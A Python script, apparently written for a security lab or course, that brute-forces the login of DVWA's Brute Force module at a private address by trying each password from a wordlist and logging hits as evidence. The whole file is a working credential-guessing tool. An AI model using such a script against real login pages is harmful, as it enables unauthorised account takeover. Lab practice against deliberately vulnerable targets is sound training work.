import argparse
from datetime import datetime
from pathlib import Path
from urllib.parse import urlencode
from urllib.request import Request, urlopen

EXITO_TEXTO = "Welcome to the password protected area"


def probar_credencial(base_url: str, cookie: str, usuario: str, clave: str, timeout: float = 4.0) -> str:
    query = urlencode({"username": usuario, "password": clave, "Login": "Login"})
    url = f"{base_url.rstrip('/')}/?{query}"
    req = Request(
        url,
        headers={
            "Cookie": cookie,
            "User-Agent": "PAI5-BruteCheck/1.0",
        },
        method="GET",
    )
    with urlopen(req, timeout=timeout) as resp:
        return resp.read().decode("utf-8", errors="replace")


def main() -> None:
    parser = argparse.ArgumentParser(description="Prueba una lista corta de contraseñas en DVWA Brute Force.")
    parser.add_argument("--url", default="http://172.18.0.3/vulnerabilities/brute", help="URL del módulo Brute Force")
    parser.add_argument("--cookie", required=True, help="Valor de cookies, ej: 'PHPSESSID=...; security=low'")
    parser.add_argument("--user", default="admin", help="Nombre de usuario a probar")
    parser.add_argument("--wordlist", required=True, help="Ruta a un archivo de texto con contraseñas (una por línea)")
    parser.add_argument("--log", default="/root/lab/evidencia_brute_py.log", help="Archivo de salida de evidencias")
    args = parser.parse_args()

    claves = [line.strip() for line in Path(args.wordlist).read_text(encoding="utf-8").splitlines() if line.strip()]
    log_path = Path(args.log)
    log_path.parent.mkdir(parents=True, exist_ok=True)

    inicio = f"=== Prueba Brute Force ({datetime.now().strftime('%Y-%m-%d %H:%M:%S')}) | usuario={args.user} ===\n"
    with log_path.open("a", encoding="utf-8") as log_file:
        log_file.write(inicio)

        for clave in claves:
            html = probar_credencial(args.url, args.cookie, args.user, clave)
            if EXITO_TEXTO in html:
                linea = f"[+] ACIERTO | usuario={args.user} | password={clave}\n"
                print(linea.strip())
                log_file.write(linea)
                break
            else:
                linea = f"[-] Fallo   | usuario={args.user} | password={clave}\n"
                print(linea.strip())
                log_file.write(linea)


if __name__ == "__main__":
    main()
